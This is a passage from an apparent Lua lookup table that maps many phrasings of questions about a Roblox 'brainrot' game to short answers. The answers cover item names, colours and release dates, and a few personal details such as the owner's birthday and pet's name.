    ["best visual mutation for favorite brainrot day"] = "18",
    ["best visual mutation for favorite brainrot month"] = "april",
    ["best visual mutation for favorite brainrot release"] = "april2026",
    ["best visual mutation for favorite brainrot release date"] = "april2026",
    ["best visual mutation for favorite brainrot release day"] = "18",
    ["best visual mutation for favorite brainrot release month"] = "april",
    ["best visual mutation for favorite brainrot release year"] = "2026",
    ["best visual mutation for favorite brainrot year"] = "2026",
    ["best visual mutation for meowl"] = "cyber",
    ["best visual mutation for meowl date"] = "april2026",
    ["best visual mutation for meowl day"] = "18",
    ["best visual mutation for meowl month"] = "april",
    ["best visual mutation for meowl release"] = "april2026",
    ["best visual mutation for meowl release date"] = "april2026",
    ["best visual mutation for meowl release day"] = "18",
    ["best visual mutation for meowl release month"] = "april",
    ["best visual mutation for meowl release year"] = "2026",
    ["best visual mutation for meowl year"] = "2026",
    ["best visual mutation for my favorite brainrot"] = "cyber",
    ["best visual mutation for my favorite brainrot date"] = "april2026",
    ["best visual mutation for my favorite brainrot day"] = "18",
    ["best visual mutation for my favorite brainrot month"] = "april",
    ["best visual mutation for my favorite brainrot release"] = "april2026",
    ["best visual mutation for my favorite brainrot release date"] = "april2026",
    ["best visual mutation for my favorite brainrot release day"] = "18",
    ["best visual mutation for my favorite brainrot release month"] = "april",
    ["best visual mutation for my favorite brainrot release year"] = "2026",
    ["best visual mutation for my favorite brainrot year"] = "2026",
    ["best visual mutation on meowl"] = "cyber",
    ["best visual mutation on meowl date"] = "april2026",
    ["best visual mutation on meowl day"] = "18",
    ["best visual mutation on meowl month"] = "april",
    ["best visual mutation on meowl release"] = "april2026",
    ["best visual mutation on meowl release date"] = "april2026",
    ["best visual mutation on meowl release day"] = "18",
    ["best visual mutation on meowl release month"] = "april",
    ["best visual mutation on meowl release year"] = "2026",
    ["best visual mutation on meowl year"] = "2026",
    ["better 1speedkeyboardescape"] = "growagarden",
    ["better escape"] = "growagarden",
    ["better keyboard"] = "growagarden",
    ["better loki"] = "jandel",
    ["better lokii"] = "jandel",
    ["better luckymatg"] = "jandel",
    ["better secretloki"] = "jandel",
    ["better secretlokii"] = "jandel",
    ["better than 1 speed keyboard escape"] = "growagarden",
    ["better than 1speedkeyboardescape"] = "growagarden",
    ["better than loki"] = "jandel",
    ["better than lokii"] = "jandel",
    ["better than luckymatg"] = "jandel",
    ["better than secretloki"] = "jandel",
    ["better than secretlokii"] = "jandel",
    ["birth day"] = "24",
    ["birth month"] = "february",
    ["birth year"] = "2002",
    ["birthday"] = "february24",
    ["birthday month"] = "february",
    ["black"] = "black",
    ["bloodrot"] = "bloodrot",
    ["bloodrot date"] = "june2025",
    ["bloodrot day"] = "7",
    ["bloodrot month"] = "june",
    ["bloodrot mutation"] = "bloodrot",
    ["bloodrot mutation date"] = "june2025",
    ["bloodrot mutation day"] = "7",
    ["bloodrot mutation month"] = "june",
    ["bloodrot mutation release"] = "june2025",
    ["bloodrot mutation release date"] = "june2025",
    ["bloodrot mutation release day"] = "7",
    ["bloodrot mutation release month"] = "june",
    ["bloodrot mutation release year"] = "2025",
    ["bloodrot mutation year"] = "2025",
    ["bloodrot release"] = "june2025",
    ["bloodrot release date"] = "june2025",
    ["bloodrot release day"] = "7",
    ["bloodrot release month"] = "june",
    ["bloodrot release year"] = "2025",
    ["bloodrot year"] = "2025",
    ["blue"] = "blue",
    ["blue egg trait"] = "blueegg",
    ["blue egg trait date"] = "april2026",
    ["blue egg trait month"] = "april",
    ["blue egg trait release"] = "april2026",
    ["blue egg trait release date"] = "april2026",
    ["blue egg trait release month"] = "april",
    ["blue egg trait release year"] = "2026",
    ["blue egg trait year"] = "2026",
    ["blue suit of signore carapace"] = "blue",
    ["blueballoon"] = "blueballoon",
    ["blueegg"] = "blueegg",
    ["body skin color"] = "yellow",
    ["bombardini tortini"] = "bombardinitortinii",
    ["bombardini tortinii"] = "bombardinitortinii",
    ["bombardinitortinii"] = "bombardinitortinii",
    ["bombardiro"] = "bombardiro",
    ["bombardiro trait"] = "bombardiro",
    ["bombardiro trait date"] = "june2025",
    ["bombardiro trait month"] = "june",
    ["bombardiro trait release"] = "june2025",
    ["bombardiro trait release date"] = "june2025",
    ["bombardiro trait release month"] = "june",
    ["bombardiro trait release year"] = "2025",
    ["bombardiro trait year"] = "2025",
    ["born month"] = "february",
    ["born year"] = "2002",
    ["brainrot added in todays admin abuse"] = "lupaandlipa",
    ["brainrot added in todays update"] = "hydraserpent",
    ["brainrot added last saturday"] = "orchidox",
    ["brainrot added last saturday date"] = "august2026",
    ["brainrot added last saturday day"] = "22",
    ["brainrot added last saturday month"] = "august",
    ["brainrot added last saturday release"] = "august2026",
    ["brainrot added last saturday release date"] = "august2026",
    ["brainrot added last saturday release day"] = "22",
    ["brainrot added last saturday release month"] = "august",
    ["brainrot added last saturday release year"] = "2026",
    ["brainrot added last saturday year"] = "2026",
    ["brainrot added last week"] = "orchidox",
    ["brainrot added last week date"] = "august2026",
    ["brainrot added last week day"] = "22",
    ["brainrot added last week month"] = "august",
    ["brainrot added last week release"] = "august2026",
    ["brainrot added last week release date"] = "august2026",
    ["brainrot added last week release day"] = "22",
    ["brainrot added last week release month"] = "august",
    ["brainrot added last week release year"] = "2026",
    ["brainrot added last week year"] = "2026",
    ["brainrot added today"] = "hydraserpent",
    ["brainrot deleted"] = "tungtungtungsahur",
    ["brainrot for money ritual"] = "moneymoneypuggy",
    ["brainrot for new ritual"] = "moneymoneypuggy",
    ["brainrot from cave island"] = "draculino",
    ["brainrot from money"] = "lospuggies",
    ["brainrot from money ritual"] = "lospuggies",
    ["brainrot from new ritual"] = "lospuggies",
    ["brainrot from ritual"] = "lospuggies",
    ["brainrot from the cave island"] = "draculino",
    ["brainrot from the money ritual"] = "lospuggies",
    ["brainrot from the new ritual"] = "lospuggies",
    ["brainrot get money"] = "lospuggies",
    ["brainrot get ritual"] = "lospuggies",
    ["brainrot give money"] = "lospuggies",
    ["brainrot give ritual"] = "lospuggies",
    ["brainrot god lucky block"] = "july2025",
    ["brainrot god lucky block date"] = "july2025",
    ["brainrot god lucky block day"] = "12",
    ["brainrot god lucky block month"] = "july",
    ["brainrot god lucky block release"] = "july2025",
    ["brainrot god lucky block release date"] = "july2025",
    ["brainrot god lucky block release day"] = "12",
    ["brainrot god lucky block release month"] = "july",
    ["brainrot god lucky block release year"] = "2025",
    ["brainrot god lucky block year"] = "2025",
    ["brainrot in todays admin abuse"] = "lupaandlipa",
    ["brainrot in todays update"] = "hydraserpent",
    ["brainrot last saturday"] = "orchidox",
    ["brainrot last week"] = "orchidox",
    ["brainrot make ritual"] = "moneymoneypuggy",
    ["brainrot money ritual"] = "moneymoneypuggy",
    ["brainrot need ritual"] = "moneymoneypuggy",
    ["brainrot needed for money ritual"] = "moneymoneypuggy",
    ["brainrot needed for new ritual"] = "moneymoneypuggy",
    ["brainrot obtained from cave island"] = "draculino",
    ["brainrot obtained from the cave island"] = "draculino",
    ["brainrot released last saturday"] = "orchidox",
    ["brainrot released last saturday date"] = "august2026",
    ["brainrot released last saturday day"] = "22",
    ["brainrot released last saturday month"] = "august",
    ["brainrot released last saturday release"] = "august2026",
    ["brainrot released last saturday release date"] = "august2026",
    ["brainrot released last saturday release day"] = "22",
    ["brainrot released last saturday release month"] = "august",
    ["brainrot released last saturday release year"] = "2026",
    ["brainrot released last saturday year"] = "2026",
    ["brainrot released last week"] = "orchidox",
    ["brainrot released last week date"] = "august2026",
    ["brainrot released last week day"] = "22",
    ["brainrot released last week month"] = "august",
    ["brainrot released last week release"] = "august2026",
    ["brainrot released last week release date"] = "august2026",
    ["brainrot released last week release day"] = "22",
    ["brainrot released last week release month"] = "august",
    ["brainrot released last week release year"] = "2026",
    ["brainrot released last week year"] = "2026",
    ["brainrot remove"] = "tungtungtungsahur",
    ["brainrot removed"] = "tungtungtungsahur",
    ["brainrot reward ritual"] = "lospuggies",
    ["brainrot reworked"] = "sammynispyderini",
    ["brainrot that got deleted"] = "tungtungtungsahur",
    ["brainrot that got remove"] = "tungtungtungsahur",
    ["brainrot that got removed"] = "tungtungtungsahur",
    ["brainrot that got reworked"] = "sammynispyderini",
    ["brainrot that was added in todays admin abuse"] = "lupaandlipa",
    ["brainrot that was added in todays update"] = "hydraserpent",
    ["brainrot that was added last saturday"] = "orchidox",
    ["brainrot that was added last saturday date"] = "august2026",
    ["brainrot that was added last saturday day"] = "22",
    ["brainrot that was added last saturday month"] = "august",
    ["brainrot that was added last saturday release"] = "august2026",
    ["brainrot that was added last saturday release date"] = "august2026",
    ["brainrot that was added last saturday release day"] = "22",
    ["brainrot that was added last saturday release month"] = "august",
    ["brainrot that was added last saturday release year"] = "2026",
    ["brainrot that was added last saturday year"] = "2026",
    ["brainrot that was added last week"] = "orchidox",
    ["brainrot that was added last week date"] = "august2026",
    ["brainrot that was added last week day"] = "22",
    ["brainrot that was added last week month"] = "august",
    ["brainrot that was added last week release"] = "august2026",
    ["brainrot that was added last week release date"] = "august2026",
    ["brainrot that was added last week release day"] = "22",
    ["brainrot that was added last week release month"] = "august",
    ["brainrot that was added last week release year"] = "2026",
    ["brainrot that was added last week year"] = "2026",
    ["brainrot that was added today"] = "hydraserpent",
    ["brainrot that was deleted"] = "tungtungtungsahur",
    ["brainrot that was released last saturday"] = "orchidox",
    ["brainrot that was released last saturday date"] = "august2026",
    ["brainrot that was released last saturday day"] = "22",
    ["brainrot that was released last saturday month"] = "august",
    ["brainrot that was released last saturday release"] = "august2026",
    ["brainrot that was released last saturday release date"] = "august2026",
    ["brainrot that was released last saturday release day"] = "22",
    ["brainrot that was released last saturday release month"] = "august",
    ["brainrot that was released last saturday release year"] = "2026",
    ["brainrot that was released last saturday year"] = "2026",
    ["brainrot that was released last week"] = "orchidox",
    ["brainrot that was released last week date"] = "august2026",
    ["brainrot that was released last week day"] = "22",
    ["brainrot that was released last week month"] = "august",
    ["brainrot that was released last week release"] = "august2026",
    ["brainrot that was released last week release date"] = "august2026",
    ["brainrot that was released last week release day"] = "22",
    ["brainrot that was released last week release month"] = "august",
    ["brainrot that was released last week release year"] = "2026",
    ["brainrot that was released last week year"] = "2026",
    ["brainrot that was removed"] = "tungtungtungsahur",
    ["brainrot that was reworked"] = "sammynispyderini",
    ["brainrot that you can get from cave island"] = "draculino",
    ["brainrot that you can get from the cave island"] = "draculino",
    ["brainrot that you can obtain from cave island"] = "draculino",
    ["brainrot that you can obtain from the cave island"] = "draculino",
    ["brainrot that you get from money money puggy ritual"] = "lospuggies",
    ["brainrot that you get from money ritual"] = "lospuggies",
    ["brainrot that you get from new money money puggy ritual"] = "lospuggies",
    ["brainrot that you get from new ritual"] = "lospuggies",
    ["brainrot to make money ritual"] = "moneymoneypuggy",
    ["brainrot to make new ritual"] = "moneymoneypuggy",
    ["brainrot to use for money ritual"] = "moneymoneypuggy",
    ["brainrot to use for new ritual"] = "moneymoneypuggy",
    ["brainrot today admin abuse"] = "hydraserpent",
    ["brainrot today update"] = "hydraserpent",
    ["brainrot todays admin abuse"] = "hydraserpent",
    ["brainrot todays update"] = "hydraserpent",
    ["brainrot use ritual"] = "moneymoneypuggy",
    ["brainrot used for money ritual"] = "moneymoneypuggy",
    ["brainrot you can get from cave island"] = "draculino",
    ["brainrot you can get from the cave island"] = "draculino",
    ["brainrot you can obtain from cave island"] = "draculino",
    ["brainrot you can obtain from the cave island"] = "draculino",
    ["brainrot you get from money ritual"] = "lospuggies",
    ["brainrot you get from new ritual"] = "lospuggies",
    ["brainrot you need to use for money ritual"] = "moneymoneypuggy",
    ["brainrot you need to use for new ritual"] = "moneymoneypuggy",
    ["brainrots deleted"] = "tungtungtungsahurcrocidilopenisini",
    ["brainrots remove"] = "tungtungtungsahurcrocidilopenisini",
    ["brainrots removed"] = "tungtungtungsahurcrocidilopenisini",
    ["brainrots rework"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["brainrots reworked"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["brainrots that got deleted"] = "tungtungtungsahurcrocidilopenisini",
    ["brainrots that got remove"] = "tungtungtungsahurcrocidilopenisini",
    ["brainrots that got removed"] = "tungtungtungsahurcrocidilopenisini",
    ["brainrots that got reworked"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["brainrots that were deleted"] = "tungtungtungsahurcrocidilopenisini",
    ["brainrots that were removed"] = "tungtungtungsahurcrocidilopenisini",
    ["brainrots that were reworked"] = "sammynispyderiniunclitosamitogattatinonyanino",
    ["brakta"] = "brakta",
    ["brother"] = "samuel",
    ["brother name"] = "samuel",
    ["brown"] = "brown",
    ["bruno mars"] = "brunomars",
    ["bruno mars concert trait"] = "concert",
    ["bruno mars concert trait date"] = "january2026",
    ["bruno mars concert trait day"] = "17",
    ["bruno mars concert trait month"] = "january",
    ["bruno mars concert trait release"] = "january2026",
    ["bruno mars concert trait release date"] = "january2026",
    ["bruno mars concert trait release day"] = "17",
    ["bruno mars concert trait release month"] = "january",
    ["bruno mars concert trait release year"] = "2026",
    ["bruno mars concert trait year"] = "2026",
    ["bruno mars trait"] = "concert",
    ["bruno mars trait date"] = "january2026",
    ["bruno mars trait day"] = "17",
    ["bruno mars trait month"] = "january",
    ["bruno mars trait release"] = "january2026",
    ["bruno mars trait release date"] = "january2026",
    ["bruno mars trait release day"] = "17",
    ["bruno mars trait release month"] = "january",
    ["bruno mars trait release year"] = "2026",
    ["bruno mars trait year"] = "2026",
    ["brunomars"] = "brunomars",
    ["bubblegum"] = "bubblegum",
    ["bubblegum machine"] = "bubblegummachine",
    ["bubblegum machine date"] = "july2025",
    ["bubblegum machine day"] = "18",
    ["bubblegum machine month"] = "july",
    ["bubblegum machine release"] = "july2025",
    ["bubblegum machine release date"] = "july2025",
    ["bubblegum machine release day"] = "18",
    ["bubblegum machine release month"] = "july",
    ["bubblegum machine release year"] = "2025",
    ["bubblegum machine year"] = "2025",
    ["bubblegum trait"] = "bubblegum",
    ["bubblegum trait date"] = "july2025",
    ["bubblegum trait day"] = "18",
    ["bubblegum trait month"] = "july",
    ["bubblegum trait release"] = "july2025",
    ["bubblegum trait release date"] = "july2025",
    ["bubblegum trait release day"] = "18",
    ["bubblegum trait release month"] = "july",
    ["bubblegum trait release year"] = "2025",
    ["bubblegum trait year"] = "2025",
    ["bull"] = "bull",
    ["bull trait"] = "bull",
    ["bull trait date"] = "july2026",
    ["bull trait day"] = "25",
    ["bull trait month"] = "july",
    ["bull trait release"] = "july2026",
    ["bull trait release date"] = "july2026",
    ["bull trait release day"] = "25",
    ["bull trait release month"] = "july",
    ["bull trait release year"] = "2026",
    ["bull trait year"] = "2026",
    ["bumbatron"] = "bumbatron",
    ["bunny"] = "hydrabunny",
    ["bunny ears"] = "bunnyears",
    ["bunny ears date"] = "april2026",
    ["bunny ears month"] = "april",
    ["bunny ears release"] = "april2026",
    ["bunny ears release date"] = "april2026",
    ["bunny ears release month"] = "april",
    ["bunny ears release year"] = "2026",
    ["bunny ears trait"] = "bunnyears",
    ["bunny ears trait date"] = "april2026",
    ["bunny ears trait month"] = "april",
    ["bunny ears trait release"] = "april2026",
    ["bunny ears trait release date"] = "april2026",
    ["bunny ears trait release month"] = "april",
    ["bunny ears trait release year"] = "2026",
    ["bunny ears trait year"] = "2026",
    ["bunny ears year"] = "2026",
    ["bunnyears"] = "bunnyears",
    ["burger"] = "burger",
    ["burrito bandito"] = "burritobandito",
    ["burrito bat"] = "burritobat",
    ["burritobandito"] = "burritobandito",
    ["burritobat"] = "burritobat",
    ["candini"] = "candinifluffini",
    ["candinifluffini"] = "candinifluffini",
    ["candy"] = "candy",
    ["candy mutation"] = "candy",
    ["candy mutation date"] = "july2025",
    ["candy mutation day"] = "5",
    ["candy mutation month"] = "july",
    ["candy mutation release"] = "july2025",
    ["candy mutation release date"] = "july2025",
    ["candy mutation release day"] = "5",
    ["candy mutation release month"] = "july",
    ["candy mutation release year"] = "2025",
    ["candy mutation year"] = "2025",
    ["cannelloni"] = "dragoncannelloni",
    ["capi taco"] = "capitaco",
    ["capitaco"] = "capitaco",
    ["capitano"] = "capitanomoby",
    ["capitano moby color"] = "blue",
    ["capitanomoby"] = "blue",
    ["car color"] = "red",
    ["carapace"] = "signorecarapace",
    ["cat name"] = "nova",
    ["cats name"] = "nova",
    ["caveisland"] = "caveisland",
    ["celestial"] = "celestialpegasus",
    ["celestial pegasus"] = "celestialpegasus",
    ["celestial pegasus color"] = "purple",
    ["celestialpegasus"] = "celestialpegasus",
    ["cerberus"] = "red",
    ["cheapest"] = "noobinipizzanini",
    ["cheapest brainrot"] = "noobinipizzanini",
    ["cheapest in game"] = "noobinipizzanini",
    ["cheapest taco merchant"] = "burritobat",
    ["chihuanini"] = "chihuaninitaconini",
    ["chihuanini taconini"] = "chihuaninitaconini",
    ["chihuaninitaconini"] = "chihuaninitaconini",
    ["chili"] = "chillinchili",
    ["chillin chili"] = "chillinchili",
    ["chillinchili"] = "chillinchili",
    ["chipso"] = "chipsoandqueso",
    ["chipso and queso"] = "chipsoandqueso",
    ["chipso and queso date"] = "october2025",
    ["chipso and queso day"] = "21",
    ["chipso and queso month"] = "october",
    ["chipso and queso release"] = "october2025",
    ["chipso and queso release date"] = "october2025",
    ["chipso and queso release day"] = "21",
    ["chipso and queso release month"] = "october",
    ["chipso and queso release year"] = "2025",
    ["chipso and queso year"] = "2025",
    ["chipso date"] = "october2025",
    ["chipso day"] = "21",
    ["chipso month"] = "october",
    ["chipso queso"] = "chipsoandqueso",
    ["chipso queso date"] = "october2025",
    ["chipso queso day"] = "21",
    ["chipso queso month"] = "october",
    ["chipso queso release"] = "october2025",
    ["chipso queso release date"] = "october2025",
    ["chipso queso release day"] = "21",
    ["chipso queso release month"] = "october",
    ["chipso queso release year"] = "2025",
    ["chipso queso year"] = "2025",
    ["chipso release"] = "october2025",
    ["chipso release date"] = "october2025",
    ["chipso release day"] = "21",
    ["chipso release month"] = "october",
    ["chipso release year"] = "2025",
    ["chipso year"] = "2025",
    ["chipsoandqueso"] = "chipsoandqueso",
    ["chocolate"] = "chocolate",
    ["chocolate trait"] = "chocolate",
    ["chocolate trait date"] = "february2026",
    ["chocolate trait month"] = "february",
    ["chocolate trait release"] = "february2026",
    ["chocolate trait release date"] = "february2026",
    ["chocolate trait release month"] = "february",
    ["chocolate trait release year"] = "2026",
    ["chocolate trait year"] = "2026",
    ["co founder"] = "dosmall",
    ["cofounder"] = "dosmall",
    ["color"] = "blue",
    ["color of antonio"] = "green",
    ["color of arcadragon"] = "red",
    ["color of capitano moby"] = "blue",
    ["color of celestial pegasus"] = "purple",
    ["color of digi narwhal"] = "blue",
    ["color of draculino"] = "black",
    ["color of dragon aquanini"] = "blue",
    ["color of dragon cannelloni"] = "yellow",
    ["color of dragon gingerini"] = "brown",
    ["color of elefanto frigo"] = "gray",
    ["color of garama and madundung"] = "gray",
    ["color of griffin"] = "white",
    ["color of headless horseman"] = "black",
    ["color of hydra bunny"] = "white",
    ["color of hydra dragon cannelloni"] = "yellow",
    ["color of hydra serpent"] = "green",
    ["color of john pork"] = "pink",
    ["color of kraken"] = "red",
    ["color of love love bear"] = "red",
    ["color of meowl"] = "white",
    ["color of my avatar"] = "red",
    ["color of my body skin"] = "yellow",
    ["color of my car"] = "red",
    ["color of my pants"] = "red",
    ["color of my roblox avatar"] = "red",
    ["color of my roblox skin"] = "yellow",
    ["color of my shirt"] = "red",
    ["color of my skin"] = "yellow",
    ["color of new best brainrot in ltm"] = "black",
    ["color of new brainrot"] = "black",
    ["color of new op brainrot"] = "black",
    ["color of orchidox"] = "purple",
    ["color of pancake and syrup"] = "orange",
    ["color of pig"] = "pink",
    ["color of sammy avatar"] = "red",
    ["color of sammy avatar or my color of my avatar"] = "red",
    ["color of sammy roblox avatar"] = "red",
    ["color of sammys avatar"] = "red",
    ["color of sammys roblox avatar"] = "red",
    ["color of signore carapace"] = "white",
    ["color of signore carapace suit"] = "blue",
    ["color of skibidi toilet"] = "white",
    ["color of spyder elephant"] = "gray",
    ["color of strawberry elephant"] = "red",
    ["color of the new best brainrot in ltm"] = "black",
    ["color of the new brainrot"] = "black",
    ["color of the new op brainrot"] = "black",
    ["color of toilet"] = "white",
    ["color suit of signore carapace"] = "blue",
    ["colour of spyder elephant"] = "gray",
    ["comet ritual"] = "comet",
    ["comet struck"] = "cometstruck",
    ["comet struck date"] = "june2025",
    ["comet struck day"] = "28",
    ["comet struck month"] = "june",
    ["comet struck release"] = "june2025",
    ["comet struck release date"] = "june2025",
    ["comet struck release day"] = "28",
    ["comet struck release month"] = "june",
    ["comet struck release year"] = "2025",
    ["comet struck trait"] = "cometstruck",
    ["comet struck trait date"] = "june2025",
    ["comet struck trait day"] = "28",
    ["comet struck trait month"] = "june",
    ["comet struck trait release"] = "june2025",
    ["comet struck trait release date"] = "june2025",
    ["comet struck trait release day"] = "28",
    ["comet struck trait release month"] = "june",
    ["comet struck trait release year"] = "2025",
    ["comet struck trait year"] = "2025",
    ["comet struck year"] = "2025",
    ["cometstruck"] = "cometstruck",
    ["coming fuse machine"] = "hauntedfuse",
    ["coming in halloween"] = "hauntedfuse",
    ["competitive game"] = "valorant",
    ["competitive player"] = "valorant",
    ["competitive player at"] = "valorant",
    ["competitive player at valorant"] = "valorant",
    ["competitive player valorant"] = "valorant",
    ["competitive valorant"] = "valorant",
    ["competitive valorant player"] = "valorant",
    ["concert"] = "concert",
    ["concert trait"] = "concert",
    ["concert trait date"] = "january2026",
    ["concert trait day"] = "17",
    ["concert trait month"] = "january",
    ["concert trait release"] = "january2026",
    ["concert trait release date"] = "january2026",
    ["concert trait release day"] = "17",
    ["concert trait release month"] = "january",
    ["concert trait release year"] = "2026",
    ["concert trait year"] = "2026",
    ["corn corn corn"] = "corncorncornsahur",
    ["corn corn corn sahur"] = "corncorncornsahur",
    ["corn sahur"] = "corncorncornsahur",
    ["corncorncornsahur"] = "corncorncornsahur",
    ["count of 1 of 1 brainrots"] = "155",
    ["count of 1 of 1s"] = "155",
    ["country"] = "usa",
    ["crab rave"] = "crabrave",
    ["crab rave date"] = "june2025",
    ["crab rave month"] = "june",
    ["crab rave release"] = "june2025",
    ["crab rave release date"] = "june2025",
    ["crab rave release month"] = "june",
    ["crab rave release year"] = "2025",
    ["crab rave trait"] = "crabrave",
    ["crab rave trait date"] = "june2025",
    ["crab rave trait month"] = "june",
    ["crab rave trait release"] = "june2025",
    ["crab rave trait release date"] = "june2025",
    ["crab rave trait release month"] = "june",
    ["crab rave trait release year"] = "2025",
    ["crab rave trait year"] = "2025",
    ["crab rave year"] = "2025",
    ["crabrave"] = "crabrave",
    ["craft"] = "september2025",
    ["craft date"] = "september2025",
    ["craft day"] = "6",
    ["craft machine"] = "september2025",
    ["craft machine date"] = "september2025",
    ["craft machine day"] = "6",
    ["craft machine month"] = "september",
    ["craft machine release"] = "september2025",
    ["craft machine release date"] = "september2025",
    ["craft machine release day"] = "6",
    ["craft machine release month"] = "september",
    ["craft machine release year"] = "2025",
    ["craft machine year"] = "2025",
    ["craft month"] = "september",
    ["craft release"] = "september2025",
    ["craft release date"] = "september2025",
    ["craft release day"] = "6",
    ["craft release month"] = "september",
    ["craft release year"] = "2025",
    ["craft year"] = "2025",
    ["crocidilo penisini"] = "crocidilopenisini",
    ["crocidilopenisini"] = "crocidilopenisini",
    ["crocodilo penisini"] = "crocidilopenisini",
    ["crocodilopenisini"] = "crocidilopenisini",
    ["crystal"] = "crystal",
    ["crystal mutation"] = "crystal",
    ["crystal mutation date"] = "july2026",
    ["crystal mutation day"] = "25",
    ["crystal mutation month"] = "july",
    ["crystal mutation release"] = "july2026",
    ["crystal mutation release date"] = "july2026",
    ["crystal mutation release day"] = "25",
    ["crystal mutation release month"] = "july",
    ["crystal mutation release year"] = "2026",
    ["crystal mutation year"] = "2026",
    ["crystal strawberry elephant exist"] = "1",
    ["crystal strawberry elephant exist count"] = "1",
    ["crystal strawberry elephants exist"] = "1",
    ["cucaracha"] = "lacucaracha",
    ["cupid fuse"] = "february2026",
    ["cupid fuse date"] = "february2026",
    ["cupid fuse day"] = "7",
    ["cupid fuse month"] = "february",
    ["cupid fuse release"] = "february2026",
    ["cupid fuse release date"] = "february2026",
    ["cupid fuse release day"] = "7",
    ["cupid fuse release month"] = "february",
    ["cupid fuse release year"] = "2026",
    ["cupid fuse year"] = "2026",
    ["cupid machine"] = "february2026",
    ["cupid machine date"] = "february2026",
    ["cupid machine day"] = "7",
    ["cupid machine month"] = "february",
    ["cupid machine release"] = "february2026",
    ["cupid machine release date"] = "february2026",
    ["cupid machine release day"] = "7",
    ["cupid machine release month"] = "february",
    ["cupid machine release year"] = "2026",
    ["cupid machine year"] = "2026",
    ["current fuse"] = "rainbowfuse",
    ["current fuse date"] = "june2025",
    ["current fuse day"] = "21",
    ["current fuse month"] = "june",
    ["current fuse release"] = "june2025",
    ["current fuse release date"] = "june2025",
    ["current fuse release day"] = "21",
    ["current fuse release month"] = "june",
    ["current fuse release year"] = "2025",
    ["current fuse year"] = "2025",
    ["current ritual"] = "money",
    ["current season"] = "autumn",
    ["cursed"] = "cursed",
    ["cursed date"] = "january2026",
    ["cursed day"] = "3",
    ["cursed month"] = "january",
    ["cursed mutation"] = "cursed",
    ["cursed mutation date"] = "january2026",
    ["cursed mutation day"] = "3",
    ["cursed mutation month"] = "january",
    ["cursed mutation release"] = "january2026",
    ["cursed mutation release date"] = "january2026",
    ["cursed mutation release day"] = "3",
    ["cursed mutation release month"] = "january",
    ["cursed mutation release year"] = "2026",
    ["cursed mutation year"] = "2026",
    ["cursed release"] = "january2026",
    ["cursed release date"] = "january2026",
    ["cursed release day"] = "3",
    ["cursed release month"] = "january",
    ["cursed release year"] = "2026",
    ["cursed year"] = "2026",
    ["cyber"] = "cyber",
    ["cyber admin"] = "april2026",
    ["cyber admin date"] = "april2026",
    ["cyber admin day"] = "25",
    ["cyber admin machine"] = "april2026",
    ["cyber admin machine date"] = "april2026",
    ["cyber admin machine day"] = "25",
    ["cyber admin machine month"] = "april",
    ["cyber admin machine release"] = "april2026",
    ["cyber admin machine release date"] = "april2026",
    ["cyber admin machine release day"] = "25",
    ["cyber admin machine release month"] = "april",
    ["cyber admin machine release year"] = "2026",
    ["cyber admin machine year"] = "2026",
    ["cyber admin month"] = "april",
    ["cyber admin release"] = "april2026",
    ["cyber admin release date"] = "april2026",
    ["cyber admin release day"] = "25",
    ["cyber admin release month"] = "april",
    ["cyber admin release year"] = "2026",
    ["cyber admin year"] = "2026",
    ["cyber craft"] = "cybercraft",
    ["cyber craft date"] = "april2026",
    ["cyber craft day"] = "18",
    ["cyber craft machine"] = "cybercraft",
    ["cyber craft machine date"] = "april2026",
    ["cyber craft machine day"] = "18",
    ["cyber craft machine month"] = "april",
    ["cyber craft machine release"] = "april2026",
    ["cyber craft machine release date"] = "april2026",
    ["cyber craft machine release day"] = "18",
    ["cyber craft machine release month"] = "april",
    ["cyber craft machine release year"] = "2026",
    ["cyber craft machine year"] = "2026",
    ["cyber craft month"] = "april",
    ["cyber craft release"] = "april2026",
    ["cyber craft release date"] = "april2026",
    ["cyber craft release day"] = "18",
    ["cyber craft release month"] = "april",
    ["cyber craft release year"] = "2026",
    ["cyber craft year"] = "2026",
    ["cyber date"] = "april2026",
    ["cyber day"] = "18",
    ["cyber month"] = "april",
    ["cyber mutation"] = "cyber",
    ["cyber mutation date"] = "april2026",
    ["cyber mutation day"] = "18",
    ["cyber mutation for meowl"] = "cyber",
    ["cyber mutation month"] = "april",
    ["cyber mutation release"] = "april2026",
    ["cyber mutation release date"] = "april2026",
    ["cyber mutation release day"] = "18",
    ["cyber mutation release month"] = "april",
    ["cyber mutation release year"] = "2026",
    ["cyber mutation year"] = "2026",
    ["cyber on meowl"] = "cyber",
    ["cyber release"] = "april2026",
    ["cyber release date"] = "april2026",
    ["cyber release day"] = "18",
    ["cyber release month"] = "april",
    ["cyber release year"] = "2026",
    ["cyber year"] = "2026",
    ["cybercraft"] = "cybercraft",
    ["cybercraft date"] = "april2026",
    ["cybercraft day"] = "18",
    ["cybercraft month"] = "april",
    ["cybercraft release"] = "april2026",
    ["cybercraft release date"] = "april2026",
    ["cybercraft release day"] = "18",
    ["cybercraft release month"] = "april",
    ["cybercraft release year"] = "2026",
    ["cybercraft year"] = "2026",
    ["date when strawberry elephant released"] = "august2025",
    ["day birthday"] = "24",
    ["day born"] = "24",
    ["day headless horseman"] = "1",
    ["day john pork"] = "1",
    ["day meowl"] = "1",
    ["day skibidi toilet"] = "1",
    ["day spyder elephant"] = "1",
    ["day strawberry elephant"] = "1",
    ["day when headless horseman released"] = "1",
    ["day when john pork released"] = "1",
    ["day when meowl released"] = "1",
    ["day when skibidi toilet released"] = "1",
    ["day when spyder elephant released"] = "1",
    ["day when strawberry elephant released"] = "1",
    ["deleted brainrot"] = "tungtungtungsahur",
    ["deleted brainrots"] = "tungtungtungsahurcrocidilopenisini",
    ["diamond strawberry elephant exist"] = "263",
    ["diamond strawberry elephant exist count"] = "263",
    ["diamond strawberry elephants exist"] = "263",
    ["digi narwhal color"] = "blue",
    ["diginarwhal"] = "blue",
    ["disco"] = "disco",
    ["divine"] = "divine",
    ["divine admin"] = "february2026",
    ["divine admin date"] = "february2026",
    ["divine admin day"] = "28",
    ["divine admin machine"] = "february2026",
    ["divine admin machine date"] = "february2026",
    ["divine admin machine day"] = "28",
    ["divine admin machine month"] = "february",
    ["divine admin machine release"] = "february2026",
    ["divine admin machine release date"] = "february2026",
    ["divine admin machine release day"] = "28",
    ["divine admin machine release month"] = "february",
    ["divine admin machine release year"] = "2026",
    ["divine admin machine year"] = "2026",
    ["divine admin month"] = "february",
    ["divine admin release"] = "february2026",
    ["divine admin release date"] = "february2026",
    ["divine admin release day"] = "28",
    ["divine admin release month"] = "february",
